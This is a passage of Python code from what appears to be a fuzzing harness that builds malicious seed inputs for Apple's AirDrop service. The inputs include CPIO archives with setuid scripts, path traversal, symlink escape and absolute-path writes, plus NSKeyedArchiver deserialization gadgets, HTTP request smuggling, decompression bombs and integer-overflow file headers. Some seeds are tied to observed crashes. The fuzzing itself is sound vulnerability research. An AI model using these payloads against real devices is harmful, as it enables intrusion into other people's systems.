            "SenderModelName": "iPhone16,2",
            "BundleID": "com.apple.finder",
            "SenderRecordData": _build_valid_x509(),
            "SenderPseudonym": os.urandom(32),
            "SenderPushToken": os.urandom(32),
            "SenderCapabilities": 7,
            "SenderNode": "node-" + str(_uuid.uuid4())[:8],
            "SenderIdentityAuthTag": os.urandom(32),
            "SenderPublicRecordData": os.urandom(64),
        },
        origin="seed",
    ))

    # 57. Ask with extremely large file count (stress Files[] array handling)
    tid = str(_uuid.uuid4()).upper()
    many_files = []
    for fi in range(200):
        many_files.append({
            "FileName": f"file_{fi:04d}.dat",
            "FileType": "public.data",
            "FileSize": random.randint(1, 100000),
            "FileBomPath": f"./file_{fi:04d}.dat",
            "FileIsDirectory": False,
        })
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data={
            "TransferID": {"id": tid},
            "TransferType": {"files": {}},
            "SenderComputerName": "Mac",
            "BundleID": "com.apple.finder",
            "ConvertMediaFormats": False,
            "TotalBytes": 99999999,
            "Files": many_files,
            "Items": [],
        },
        origin="seed",
    ))

    # 58. Upload with CPIO device node (bypasses file type checks?)
    seeds.append(AirDropInput(
        endpoint="Upload",
        filename="devnode",
        file_content=b"",
        cpio_entries=[
            (".", b"", 0o40755),
            ("./devnull", b"", 0o60666),    # block device (mode S_IFBLK)
            ("./chardev", b"", 0o20666),    # char device (mode S_IFCHR)
            ("TRAILER!!!", b"", 0),
        ],
        origin="seed",
    ))

    # 59. Upload with CPIO setuid binary (privilege escalation attempt)
    seeds.append(AirDropInput(
        endpoint="Upload",
        filename="suid.sh",
        file_content=b"#!/bin/sh\nid\n",
        cpio_entries=[
            (".", b"", 0o40755),
            ("./suid.sh", b"#!/bin/sh\nid\n", 0o104755),   # setuid bit
            ("./sgid.sh", b"#!/bin/sh\nwhoami\n", 0o102755),  # setgid bit
            ("TRAILER!!!", b"", 0),
        ],
        origin="seed",
    ))

    # 60. Upload with CPIO absolute path (bypass relative path protection)
    seeds.append(AirDropInput(
        endpoint="Upload",
        filename="abs.txt",
        file_content=b"absolute path write\n",
        cpio_entries=[
            (".", b"", 0o40755),
            ("/tmp/airdrop_abs_write", b"GOT ABSOLUTE\n", 0o100644),
            ("TRAILER!!!", b"", 0),
        ],
        origin="seed",
    ))

    # 61. Upload with CPIO embedded null byte in filename
    seeds.append(AirDropInput(
        endpoint="Upload",
        filename="null.txt",
        file_content=b"null in name\n",
        cpio_entries=[
            (".", b"", 0o40755),
            ("./safe\x00../../etc/passwd", b"null_traversal\n", 0o100644),
            ("TRAILER!!!", b"", 0),
        ],
        origin="seed",
    ))

    # 62. Ask with deserialization gadget chain attempt
    # NSKeyedArchiver data as a plist field value
    import plistlib as _pl
    archiver_plist = _pl.dumps({
        "$version": 100000,
        "$archiver": "NSKeyedArchiver",
        "$top": {"root": {"CF$UID": 1}},
        "$objects": [
            "$null",
            {
                "$class": {"CF$UID": 2},
                "NS.string": "file:///etc/passwd",
            },
            {
                "$classname": "NSURL",
                "$classes": ["NSURL", "NSObject"],
            },
        ],
    }, fmt=_pl.FMT_BINARY)
    tid = str(_uuid.uuid4()).upper()
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data={
            "TransferID": {"id": tid},
            "TransferType": {"files": {}},
            "SenderComputerName": "Mac",
            "BundleID": "com.apple.finder",
            "FileIcon": archiver_plist,
            "Files": [{
                "FileName": "gadget.txt",
                "FileType": "public.data",
                "FileSize": 12,
                "FileBomPath": "./gadget.txt",
                "FileIsDirectory": False,
            }],
            "Items": [],
        },
        origin="seed",
    ))

    # 63. Upload with extremely long filename (buffer overflow in path handling)
    long_name = "A" * 4095 + ".txt"
    seeds.append(AirDropInput(
        endpoint="Upload",
        filename=long_name,
        file_content=b"long name\n",
        origin="seed",
    ))

    # 64. Discover with JSON content-type (exercises different parser path)
    json_body = b'{"SenderComputerName":"Mac","BundleID":"com.apple.finder"}'
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"POST /Discover HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Content-Type: application/json\r\n"
            b"Content-Length: " + str(len(json_body)).encode() + b"\r\n"
            b"Connection: close\r\n"
            b"\r\n"
        ) + json_body,
        origin="seed",
    ))

    # 65. HTTP method fuzzing — PUT/DELETE/PATCH on AirDrop endpoints
    body_put = _ep({"SenderComputerName": "Mac", "BundleID": "com.apple.finder"})
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"PUT /Discover HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Content-Type: application/octet-stream\r\n"
            b"Content-Length: " + str(len(body_put)).encode() + b"\r\n"
            b"Connection: close\r\n"
            b"\r\n"
        ) + body_put,
        origin="seed",
    ))

    # 66. Upload with DVZip nested compression (compressed data that decompresses to DVZip)
    import zlib as _zlib3
    inner_cpio = build_cpio("nested.txt", b"nested dvzip\n")
    inner_dvzip = dvzip_compress(inner_cpio)
    # Compress the DVZip data again (double compression)
    outer_compressed = _zlib3.compress(inner_dvzip, 6)
    outer_dvzip = _struct.pack(">I", len(outer_compressed)) + outer_compressed
    seeds.append(AirDropInput(
        endpoint="Upload",
        filename="nested.txt",
        file_content=b"nested dvzip\n",
        dvzip_raw=outer_dvzip,
        origin="seed",
    ))

    # ── V14: Protocol sequence seeds (multi-step chains) ─────

    # 67. Discover → Ask sequence (standard AirDrop flow)
    seq_tid = str(_uuid.uuid4()).upper()
    seq_ask_plist, _ = make_ask_plist("seqtest.txt", 100, transfer_id=seq_tid)
    seeds.append(AirDropInput(
        endpoint="Discover",
        plist_data={
            "SenderComputerName": "Mac",
            "BundleID": "com.apple.finder",
            "SenderModelName": "MacBookPro18,3",
            "SenderID": str(_uuid.uuid4()).upper(),
        },
        origin="seed",
        sequence_steps=[
            AirDropInput(
                endpoint="Ask",
                plist_data=seq_ask_plist,
                origin="seed",
            ),
        ],
    ))

    # 68. Discover → Ask → Upload full chain (reaches Upload processing)
    seq_tid2 = str(_uuid.uuid4()).upper()
    seq_ask_plist2, _ = make_ask_plist("chain.txt", 50, transfer_id=seq_tid2)
    seeds.append(AirDropInput(
        endpoint="Discover",
        plist_data={
            "SenderComputerName": "Mac",
            "BundleID": "com.apple.finder",
        },
        origin="seed",
        sequence_steps=[
            AirDropInput(
                endpoint="Ask",
                plist_data=seq_ask_plist2,
                origin="seed",
            ),
            AirDropInput(
                endpoint="Upload",
                filename="chain.txt",
                file_content=b"chained upload\n",
                http_headers={"X-AirDrop-Transfer-ID": seq_tid2},
                origin="seed",
            ),
        ],
    ))

    # 69. Ask → Upload sequence (skip Discover, direct Ask then Upload)
    seq_tid3 = str(_uuid.uuid4()).upper()
    seq_ask_plist3, _ = make_ask_plist("direct.txt", 200, transfer_id=seq_tid3)
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data=seq_ask_plist3,
        origin="seed",
        sequence_steps=[
            AirDropInput(
                endpoint="Upload",
                filename="direct.txt",
                file_content=b"direct upload after ask\n",
                http_headers={"X-AirDrop-Transfer-ID": seq_tid3},
                origin="seed",
            ),
        ],
    ))

    # 70. Discover → Ask with SenderIsMe=True → Upload (auto-accept bypass)
    seq_tid4 = str(_uuid.uuid4()).upper()
    seeds.append(AirDropInput(
        endpoint="Discover",
        plist_data={
            "SenderComputerName": "Mac",
            "BundleID": "com.apple.finder",
            "SenderID": "486ac2a94ac6",
        },
        origin="seed",
        sequence_steps=[
            AirDropInput(
                endpoint="Ask",
                plist_data={
                    "TransferID": {"id": seq_tid4},
                    "TransferType": {"files": {}},
                    "SenderComputerName": "Mac",
                    "BundleID": "com.apple.finder",
                    "SenderModelName": "MacBook Pro",
                    "SenderID": "486ac2a94ac6",
                    "SenderIsMe": True,
                    "ConvertMediaFormats": False,
                    "Files": [{
                        "FileName": "selfchain.txt",
                        "FileType": "public.data",
                        "FileSize": 20,
                        "FileBomPath": "./selfchain.txt",
                        "FileIsDirectory": False,
                    }],
                    "Items": [],
                },
                origin="seed",
            ),
            AirDropInput(
                endpoint="Upload",
                filename="selfchain.txt",
                file_content=b"auto-accept upload\n",
                origin="seed",
            ),
        ],
    ))

    # 71. Ask → Upload with CPIO symlink attack (reach Upload parser via sequence)
    seq_tid5 = str(_uuid.uuid4()).upper()
    seq_ask_plist5, _ = make_ask_plist("payload.txt", 100, transfer_id=seq_tid5)
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data=seq_ask_plist5,
        origin="seed",
        sequence_steps=[
            AirDropInput(
                endpoint="Upload",
                filename="payload.txt",
                file_content=b"escaped!\n",
                cpio_entries=[
                    (".", b"", 0o40755),
                    ("./link", b"/tmp", 0o120777),
                    ("./link/pwned.txt", b"escaped!\n", 0o100644),
                ],
                origin="seed",
            ),
        ],
    ))

    # 72. Ask → Upload with DVZip decompression bomb (via sequence)
    seq_tid6 = str(_uuid.uuid4()).upper()
    seq_ask_plist6, _ = make_ask_plist("bomb.dat", 1048576, transfer_id=seq_tid6)
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data=seq_ask_plist6,
        origin="seed",
        sequence_steps=[
            AirDropInput(
                endpoint="Upload",
                filename="bomb.dat",
                file_content=bomb_data[:100],
                dvzip_raw=bomb_dvzip,
                origin="seed",
            ),
        ],
    ))

    # 73. Discover → Cancel sequence (trigger cleanup of incomplete transfer)
    seq_tid7 = str(_uuid.uuid4()).upper()
    seeds.append(AirDropInput(
        endpoint="Discover",
        plist_data={
            "SenderComputerName": "Mac",
            "BundleID": "com.apple.finder",
        },
        origin="seed",
        sequence_steps=[
            AirDropInput(
                endpoint="Cancel",
                plist_data={
                    "TransferID": {"id": seq_tid7},
                },
                origin="seed",
            ),
        ],
    ))

    # 74. Ask → Ask → Ask (rapid re-ask, race condition / UAF)
    seq_tid8a = str(_uuid.uuid4()).upper()
    seq_tid8b = str(_uuid.uuid4()).upper()
    seq_tid8c = str(_uuid.uuid4()).upper()
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data={
            "TransferID": {"id": seq_tid8a},
            "TransferType": {"files": {}},
            "SenderComputerName": "Mac",
            "BundleID": "com.apple.finder",
            "Files": [{"FileName": "r1.txt", "FileType": "public.data",
                        "FileSize": 10, "FileBomPath": "./r1.txt",
                        "FileIsDirectory": False}],
            "Items": [],
        },
        origin="seed",
        sequence_steps=[
            AirDropInput(
                endpoint="Ask",
                plist_data={
                    "TransferID": {"id": seq_tid8b},
                    "TransferType": {"files": {}},
                    "SenderComputerName": "Mac",
                    "BundleID": "com.apple.finder",
                    "Files": [{"FileName": "r2.txt", "FileType": "public.data",
                                "FileSize": 10, "FileBomPath": "./r2.txt",
                                "FileIsDirectory": False}],
                    "Items": [],
                },
                origin="seed",
            ),
            AirDropInput(
                endpoint="Ask",
                plist_data={
                    "TransferID": {"id": seq_tid8c},
                    "TransferType": {"files": {}},
                    "SenderComputerName": "Mac",
                    "BundleID": "com.apple.finder",
                    "Files": [{"FileName": "r3.txt", "FileType": "public.data",
                                "FileSize": 10, "FileBomPath": "./r3.txt",
                                "FileIsDirectory": False}],
                    "Items": [],
                },
                origin="seed",
            ),
        ],
    ))

    # ── V17: Memory corruption targeted seeds ─────────────────

    # MC1: bplist with offset table pointing past buffer (heap OOB read)
    mc_plist = {"SenderComputerName": "Mac", "SenderID": "test", "BundleID": "com.apple.finder"}
    mc_raw = bytearray(plistlib.dumps(mc_plist, fmt=plistlib.FMT_BINARY))
    if len(mc_raw) >= 34:
        mc_ts = len(mc_raw) - 32
        mc_ot = struct.unpack_from(">Q", mc_raw, mc_ts + 24)[0]
        mc_os = mc_raw[mc_ts + 6]  # offset_size
        # Set first offset entry to point past buffer end
        if mc_os <= 4 and 8 <= mc_ot < mc_ts:
            oob_val = len(mc_raw) + 0x10000
            for _i in range(mc_os):
                _shift = (mc_os - 1 - _i) * 8
                mc_raw[mc_ot + _i] = (oob_val >> _shift) & 0xFF
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"POST /Discover HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Content-Length: " + str(len(mc_raw)).encode() + b"\r\n"
            b"Content-Type: application/octet-stream\r\n"
            b"Connection: close\r\n\r\n"
        ) + bytes(mc_raw),
        origin="seed",
    ))

    # MC2: HTTP Content-Length >> actual body (server reads past allocation)
    mc_body = plistlib.dumps({"SenderComputerName": "Mac"}, fmt=plistlib.FMT_BINARY)
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"POST /Discover HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Content-Length: 1000000\r\n"  # Claims 1MB, body is ~50 bytes
            b"Content-Type: application/octet-stream\r\n"
            b"Connection: close\r\n\r\n"
        ) + mc_body,
        origin="seed",
    ))

    # MC3: Chunked transfer with overflow chunk size (targets nw_protocol_http1)
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"POST /Discover HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Transfer-Encoding: chunked\r\n"
            b"Content-Type: application/octet-stream\r\n"
            b"Connection: close\r\n\r\n"
            b"FFFFFFFFFFFFFFFF\r\n"  # 2^64 - 1 chunk size
            + mc_body[:32] +
            b"\r\n0\r\n\r\n"
        ),
        origin="seed",
    ))

    # MC4: NSKeyedArchiver with class substitution (deserialization attack)
    mc_keyed = {
        "$archiver": "NSKeyedArchiver",
        "$version": 100000,
        "$top": {"root": 1},
        "$objects": [
            "$null",
            {"$class": 2, "NS.data": b"\xff" * 200},
            {"$classname": "NSConcreteTask", "$classes": ["NSConcreteTask", "NSObject"]},
        ],
    }
    try:
        mc_keyed_raw = plistlib.dumps(mc_keyed, fmt=plistlib.FMT_BINARY)
        seeds.append(AirDropInput(
            endpoint="Discover",
            raw_bytes=(
                b"POST /Discover HTTP/1.1\r\n"
                b"Host: localhost\r\n"
                b"Content-Length: " + str(len(mc_keyed_raw)).encode() + b"\r\n"
                b"Content-Type: application/octet-stream\r\n"
                b"Connection: close\r\n\r\n"
            ) + mc_keyed_raw,
            origin="seed",
        ))
    except Exception:
        pass

    # MC5: DER with length field claiming 4GB (heap OOB)
    mc_der = (
        b"\x30\x84\xFF\xFF\xFF\xFF"  # SEQUENCE, length=4GB
        + b"\x30\x03\x02\x01\x00" * 10
    )
    seeds.append(AirDropInput(
        endpoint="Discover",
        plist_data={
            "SenderComputerName": "iPhone",
            "SenderRecordData": mc_der,
            "SenderCapabilities": 1,
        },
        origin="seed",
    ))

    # MC6: Partial HTTP request (no headers end) — targets nw_protocol_http1_connect null deref
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=b"POST /Discover HTTP/1.1\r\nHost: localhost\r\nContent-Length: 100\r\n",
        origin="seed",
    ))

    # MC7: DVZip with UINT32_MAX + valid chunk (signed/unsigned confusion)
    mc_cpio = build_cpio("mc.txt", b"memcorrupt\n")
    import zlib as _mc_zlib
    mc_compressed = _mc_zlib.compress(mc_cpio, 6)
    mc_dvzip = struct.pack(">I", 0xFFFFFFFF) + mc_compressed[:8]
    mc_dvzip += struct.pack(">I", len(mc_compressed)) + mc_compressed
    seeds.append(AirDropInput(
        endpoint="Upload",
        filename="mc.txt",
        file_content=b"memcorrupt\n",
        dvzip_raw=mc_dvzip,
        origin="seed",
    ))

    # MC8: Ask with PNG FileIcon having integer overflow dimensions (w*h*4 wraps)
    mc_png = (
        b"\x89PNG\r\n\x1a\n"
        b"\x00\x00\x00\rIHDR"
        + struct.pack(">II", 0x40000001, 4)  # width*height*4 wraps to 16 on 32-bit
        + b"\x08\x06\x00\x00\x00"
        + b"\x00\x00\x00\x00"
        + b"\x00\x00\x00\x00IEND\xae\x42\x60\x82"
    )
    mc_ask_tid = str(_uuid.uuid4()).upper()
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data={
            "TransferID": {"id": mc_ask_tid},
            "TransferType": {"files": {}},
            "SenderComputerName": "Mac",
            "BundleID": "com.apple.finder",
            "FileIcon": mc_png,
            "SmallFileIcon": mc_png,
            "Files": [{"FileName": "mc.png", "FileType": "public.png",
                        "FileSize": 100, "FileBomPath": "./mc.png", "FileIsDirectory": False}],
            "Items": [],
        },
        origin="seed",
    ))

    # MC9: HTTP with both CL + TE (request smuggling — nw_protocol_http1 confusion)
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"POST /Discover HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Content-Length: 5\r\n"
            b"Transfer-Encoding: chunked\r\n"
            b"Content-Type: application/octet-stream\r\n"
            b"Connection: keep-alive\r\n\r\n"
            b"0\r\n\r\nPOST /Ask HTTP/1.1\r\nHost: localhost\r\n"
            b"Content-Length: 0\r\nConnection: close\r\n\r\n"
        ),
        origin="seed",
    ))

    # MC10: CPIO with namesize=0 but name present (strlen vs explicit size confusion)
    def _mc_odc(name, data, mode, namesize_override=None, fsize_override=None):
        nb = name.encode("utf-8") + b"\x00"
        ns = namesize_override if namesize_override is not None else len(nb)
        fs = fsize_override if fsize_override is not None else len(data)
        return (
            b"070707"
            + b"%06o" % 0 + b"%06o" % 1 + b"%06o" % mode
            + b"%06o" % 501 + b"%06o" % 20 + b"%06o" % 1
            + b"%06o" % 0 + b"%011o" % 0
            + b"%06o" % (ns & 0o777777) + b"%011o" % (fs & 0o77777777777)
        ) + nb + data
    mc_cpio2 = (
        _mc_odc(".", b"", 0o40755)
        + _mc_odc("./overflow.txt", b"data", 0o100644, namesize_override=0)
        + _mc_odc("TRAILER!!!", b"", 0)
    )
    seeds.append(AirDropInput(
        endpoint="Upload",
        filename="overflow.txt",
        file_content=b"data",
        dvzip_raw=dvzip_compress(mc_cpio2),
        origin="seed",
    ))

    # MC11: bplist with circular reference (object 0 points to itself)
    mc_circ = bytearray(plistlib.dumps({"a": [1, 2, 3]}, fmt=plistlib.FMT_BINARY))
    if len(mc_circ) >= 34:
        mc_circ_ts = len(mc_circ) - 32
        mc_circ_ors = mc_circ[mc_circ_ts + 7]  # obj_ref_size
        mc_circ_top = struct.unpack_from(">Q", mc_circ, mc_circ_ts + 16)[0]
        mc_circ_oto = struct.unpack_from(">Q", mc_circ, mc_circ_ts + 24)[0]
        mc_circ_osz = mc_circ[mc_circ_ts + 6]
        if mc_circ_top < 50 and mc_circ_osz <= 4 and 8 <= mc_circ_oto < mc_circ_ts:
            # Find root object position
            mc_rp = mc_circ_oto + mc_circ_top * mc_circ_osz
            if mc_rp + mc_circ_osz <= mc_circ_ts:
                mc_root_off = 0
                for _ii in range(mc_circ_osz):
                    mc_root_off = (mc_root_off << 8) | mc_circ[mc_rp + _ii]
                if 8 <= mc_root_off < mc_circ_oto:
                    # Make it a dict (0xD1 = dict with 1 pair) referencing itself
                    mc_circ[mc_root_off] = 0xD1
                    if mc_root_off + 1 + mc_circ_ors * 2 <= mc_circ_oto:
                        for _ii in range(mc_circ_ors):
                            _shift = (mc_circ_ors - 1 - _ii) * 8
                            mc_circ[mc_root_off + 1 + _ii] = (mc_circ_top >> _shift) & 0xFF
                            mc_circ[mc_root_off + 1 + mc_circ_ors + _ii] = (mc_circ_top >> _shift) & 0xFF
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"POST /Discover HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Content-Length: " + str(len(mc_circ)).encode() + b"\r\n"
            b"Content-Type: application/octet-stream\r\n"
            b"Connection: close\r\n\r\n"
        ) + bytes(mc_circ),
        origin="seed",
    ))

    # MC12: Ask MediaCapabilities endpoint (if it exists — undocumented)
    seeds.append(AirDropInput(
        endpoint="MediaCapabilities",
        plist_data={"SenderComputerName": "Mac", "MediaFormats": {"video": True}},
        origin="seed",
    ))

    # MC13: Cancel endpoint with no prior Ask (state confusion)
    seeds.append(AirDropInput(
        endpoint="Cancel",
        plist_data={"TransferID": {"id": str(_uuid.uuid4()).upper()}, "SenderComputerName": "Mac"},
        origin="seed",
    ))

    # ── V18: SIGSEGV-targeted seeds ──────────────────────────
    # Based on crash analysis: SIGSEGV at nw_protocol_http1_connect+848
    # null deref at 0x300. Triggered by Ask requests and Upload path fuzz.
    # The crash is in Network.framework's HTTP/1.1 connection handler.

    # SG1: Ask with havoc-style arith8 (original SIGSEGV trigger from v13)
    sg_ask_tid = str(_uuid.uuid4()).upper()
    sg_ask_plist = {
        "TransferID": {"id": sg_ask_tid},
        "TransferType": {"files": {}},
        "SenderComputerName": "Mac",
        "BundleID": "com.apple.finder",
        "SenderModelName": "MacBook Pro",
        "SenderID": "486ac2a94ac6",
        "ConvertMediaFormats": False,
        "Files": [{"FileName": "test.txt", "FileType": "public.data",
                    "FileSize": 12, "FileBomPath": "./test.txt",
                    "FileIsDirectory": False, "ShouldConvertMediaFormats": False}],
        "Items": [],
    }
    sg_ask_raw = plistlib.dumps(sg_ask_plist, fmt=plistlib.FMT_BINARY)
    seeds.append(AirDropInput(
        endpoint="Ask",
        raw_bytes=(
            b"POST /Ask HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Content-Length: " + str(len(sg_ask_raw)).encode() + b"\r\n"
            b"Content-Type: application/octet-stream\r\n"
            b"Connection: keep-alive\r\n\r\n"
        ) + sg_ask_raw,
        origin="seed",
    ))

    # SG2: Ask with timing race — cancel during ask (v13 SIGSEGV trigger)
    sg_race_plist = dict(sg_ask_plist)
    sg_race_plist["TransferCancelled"] = True
    sg_race_plist["TransferDone"] = True
    sg_race_plist["Files"] = [{"FileName": "cancel_race.txt", "FileType": "public.data", "FileSize": 100}]
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data=sg_race_plist,
        origin="seed",
    ))

    # SG3: Upload with fuzzed path (v14 SIGSEGV trigger)
    for fuzz_path in ["upload", "Upload/../../etc", "Upload%00hidden",
                       "Upload HTTP/1.1\r\nHost: x\r\n\r\nGET /", "Upload/../Ask"]:
        seeds.append(AirDropInput(
            endpoint=fuzz_path,
            plist_data={"BundleID": "com.apple.finder"},
            origin="seed",
        ))

    # SG4: HTTP keep-alive → rapid second request (nw_protocol_http1 state confusion)
    sg_body = plistlib.dumps({"SenderComputerName": "Mac"}, fmt=plistlib.FMT_BINARY)
    sg_req1 = (
        b"POST /Discover HTTP/1.1\r\n"
        b"Host: localhost\r\n"
        b"Content-Length: " + str(len(sg_body)).encode() + b"\r\n"
        b"Content-Type: application/octet-stream\r\n"
        b"Connection: keep-alive\r\n\r\n"
    ) + sg_body
    sg_req2 = (
        b"POST /Ask HTTP/1.1\r\n"
        b"Host: localhost\r\n"
        b"Content-Length: 0\r\n"
        b"Connection: close\r\n\r\n"
    )
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=sg_req1 + sg_req2,
        origin="seed",
    ))

    # SG5: HTTP with no Content-Length and no Transfer-Encoding (ambiguous body)
    seeds.append(AirDropInput(
        endpoint="Ask",
        raw_bytes=(
            b"POST /Ask HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Content-Type: application/octet-stream\r\n"
            b"Connection: close\r\n\r\n"
        ) + sg_ask_raw,
        origin="seed",
    ))

    # SG6: HTTP/1.0 (no keep-alive support — forces different code path)
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"POST /Discover HTTP/1.0\r\n"
            b"Host: localhost\r\n"
            b"Content-Length: " + str(len(sg_body)).encode() + b"\r\n"
            b"Content-Type: application/octet-stream\r\n\r\n"
        ) + sg_body,
        origin="seed",
    ))

    # SG7: Extremely long header line (nw_protocol_http1 buffer handling)
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"POST /Discover HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"X-Fuzz: " + b"A" * 65536 + b"\r\n"
            b"Content-Length: " + str(len(sg_body)).encode() + b"\r\n"
            b"Content-Type: application/octet-stream\r\n"
            b"Connection: close\r\n\r\n"
        ) + sg_body,
        origin="seed",
    ))

    # SG8: Discover → Ask → Upload sequence (reach deeper parsing)
    sg_disc = AirDropInput(
        endpoint="Discover",
        plist_data={"SenderComputerName": "Mac", "BundleID": "com.apple.finder"},
        origin="seed",
    )
    sg_seq_ask = AirDropInput(
        endpoint="Ask",
        plist_data=sg_ask_plist,
        origin="seed",
    )
    sg_seq_upload = AirDropInput(
        endpoint="Upload",
        filename="test.txt",
        file_content=b"sequence test\n",
        origin="seed",
    )
    sg_disc.sequence_steps = [sg_seq_ask, sg_seq_upload]
    seeds.append(sg_disc)

    # SG9: Ask with very large FileSize (triggers nw_protocol_http1 buffer alloc)
    sg_bigask_plist = {
        "TransferID": {"id": str(_uuid.uuid4()).upper()},
        "TransferType": {"files": {}},
        "SenderComputerName": "Mac",
        "BundleID": "com.apple.finder",
        "ConvertMediaFormats": False,
        "Files": [{"FileName": "big.bin", "FileType": "public.data",
                    "FileSize": 0x7FFFFFFFFFFFFFFF,
                    "FileBomPath": "./big.bin", "FileIsDirectory": False}],
        "Items": [],
    }
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data=sg_bigask_plist,
        origin="seed",
    ))

    # SG10: Multiple Connection headers (nw_protocol_http1 parsing confusion)
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"POST /Discover HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Connection: keep-alive\r\n"
            b"Connection: close\r\n"
            b"Connection: upgrade\r\n"
            b"Content-Length: " + str(len(sg_body)).encode() + b"\r\n"
            b"Content-Type: application/octet-stream\r\n\r\n"
        ) + sg_body,
        origin="seed",
    ))

    # SG11: HTTP with \0 in header value (C string truncation → state mismatch)
    seeds.append(AirDropInput(
        endpoint="Ask",
        raw_bytes=(
            b"POST /Ask HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Content-Length: " + str(len(sg_ask_raw)).encode() + b"\x00999999\r\n"
            b"Content-Type: application/octet-stream\r\n"
            b"Connection: close\r\n\r\n"
        ) + sg_ask_raw,
        origin="seed",
    ))

    # SG12: Upload with wrong Content-Type (parseDiscoverRequest applied to CPIO)
    sg_upload_cpio = build_cpio("test.txt", b"type confusion\n")
    sg_upload_dvzip = dvzip_compress(sg_upload_cpio)
    seeds.append(AirDropInput(
        endpoint="Upload",
        raw_bytes=(
            b"POST /Upload HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Content-Length: " + str(len(sg_upload_dvzip)).encode() + b"\r\n"
            b"Content-Type: application/x-plist\r\n"
            b"Connection: close\r\n\r\n"
        ) + sg_upload_dvzip,
        origin="seed",
    ))

    # SG13: GET request to endpoints (completely wrong method for nw_protocol_http1)
    for ep in ["Discover", "Ask", "Upload"]:
        seeds.append(AirDropInput(
            endpoint=ep,
            raw_bytes=f"GET /{ep} HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n".encode(),
            origin="seed",
        ))

    # SG14: Send raw binary (not HTTP at all — triggers nw_protocol_http1_connect directly)
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=b"\x00" * 16 + b"\x16\x03\x01" + b"\xff" * 256,
        origin="seed",
    ))

    # SG15: Very small HTTP (minimal valid request — edge case in parser init)
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=b"POST / HTTP/1.1\r\n\r\n",
        origin="seed",
    ))

    # SG16: Ask with handleReadStreamEvent targeted fields
    sg_stream_plist = dict(sg_ask_plist)
    sg_stream_plist["TransferID"] = {"id": sg_ask_tid}
    # Add fields that trigger handleReadStreamEvent code paths
    sg_stream_plist["MediaCapabilities"] = {"video": True, "audio": True}
    sg_stream_plist["ReceiverMediaCapabilities"] = True
    sg_stream_plist["SupportsContentPushTransfer"] = True
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data=sg_stream_plist,
        origin="seed",
    ))

    # ── V19: Deep parsing seeds ─────────────────────────────────

    # DP1: Discover with large SenderRecordData (DER cert — deep parsing)
    # SenderRecordData is parsed as a DER X.509 certificate by SecTrustEvaluate
    # Malformed DER can trigger CFDataCreate overread, ASN1 recursion
    dp_der_cert = (
        b"\x30\x82\x04\x00"      # SEQUENCE, ~1024 bytes
        b"\x30\x82\x02\x00"      # tbsCertificate SEQUENCE
        b"\xa0\x03\x02\x01\x02"  # version: v3
        b"\x02\x08\xff\xff\xff\xff\xff\xff\xff\xff"  # serialNumber: huge
        b"\x30\x0d"              # algorithm
        b"\x06\x09\x2a\x86\x48\x86\xf7\x0d\x01\x01\x0b"  # sha256WithRSA
        b"\x05\x00"
    )
    dp_der_cert += b"\x30\x82\x01\x00" + b"\x41" * 256  # issuer RDN data
    dp_der_cert += b"\x30\x82\x01\x00" + b"\x42" * 256  # subject
    dp_der_cert += b"\x30\x82\x01\x00" + b"\x43" * 256  # subjectPublicKeyInfo
    seeds.append(AirDropInput(
        endpoint="Discover",
        plist_data={
            "SenderComputerName": "DP1-DERDeep",
            "SenderModelName": "MacBookPro18,3",
            "SenderID": str(_uuid.uuid4()).upper(),
            "BundleID": "com.apple.finder",
            "SenderRecordData": dp_der_cert,
        },
        origin="seed",
    ))

    # DP2: Discover with NSKeyedArchiver-encoded SenderRecordData
    # Tests what happens when sharingd gets an NSKeyed archive where
    # it expects raw DER bytes
    try:
        dp_keyed_discover = plistlib.dumps({
            "$archiver": "NSKeyedArchiver",
            "$version": 100000,
            "$top": {"root": 1},
            "$objects": [
                "$null",
                {
                    "$class": 2,
                    "SenderComputerName": "DP2-KeyedDiscover",
                    "SenderID": str(_uuid.uuid4()).upper(),
                },
                {
                    "$classname": "NSDictionary",
                    "$classes": ["NSDictionary", "NSObject"],
                },
            ],
        }, fmt=plistlib.FMT_BINARY)
        seeds.append(AirDropInput(
            endpoint="Discover",
            raw_bytes=(
                b"POST /Discover HTTP/1.1\r\n"
                b"Host: localhost\r\n"
                b"Content-Length: " + str(len(dp_keyed_discover)).encode() + b"\r\n"
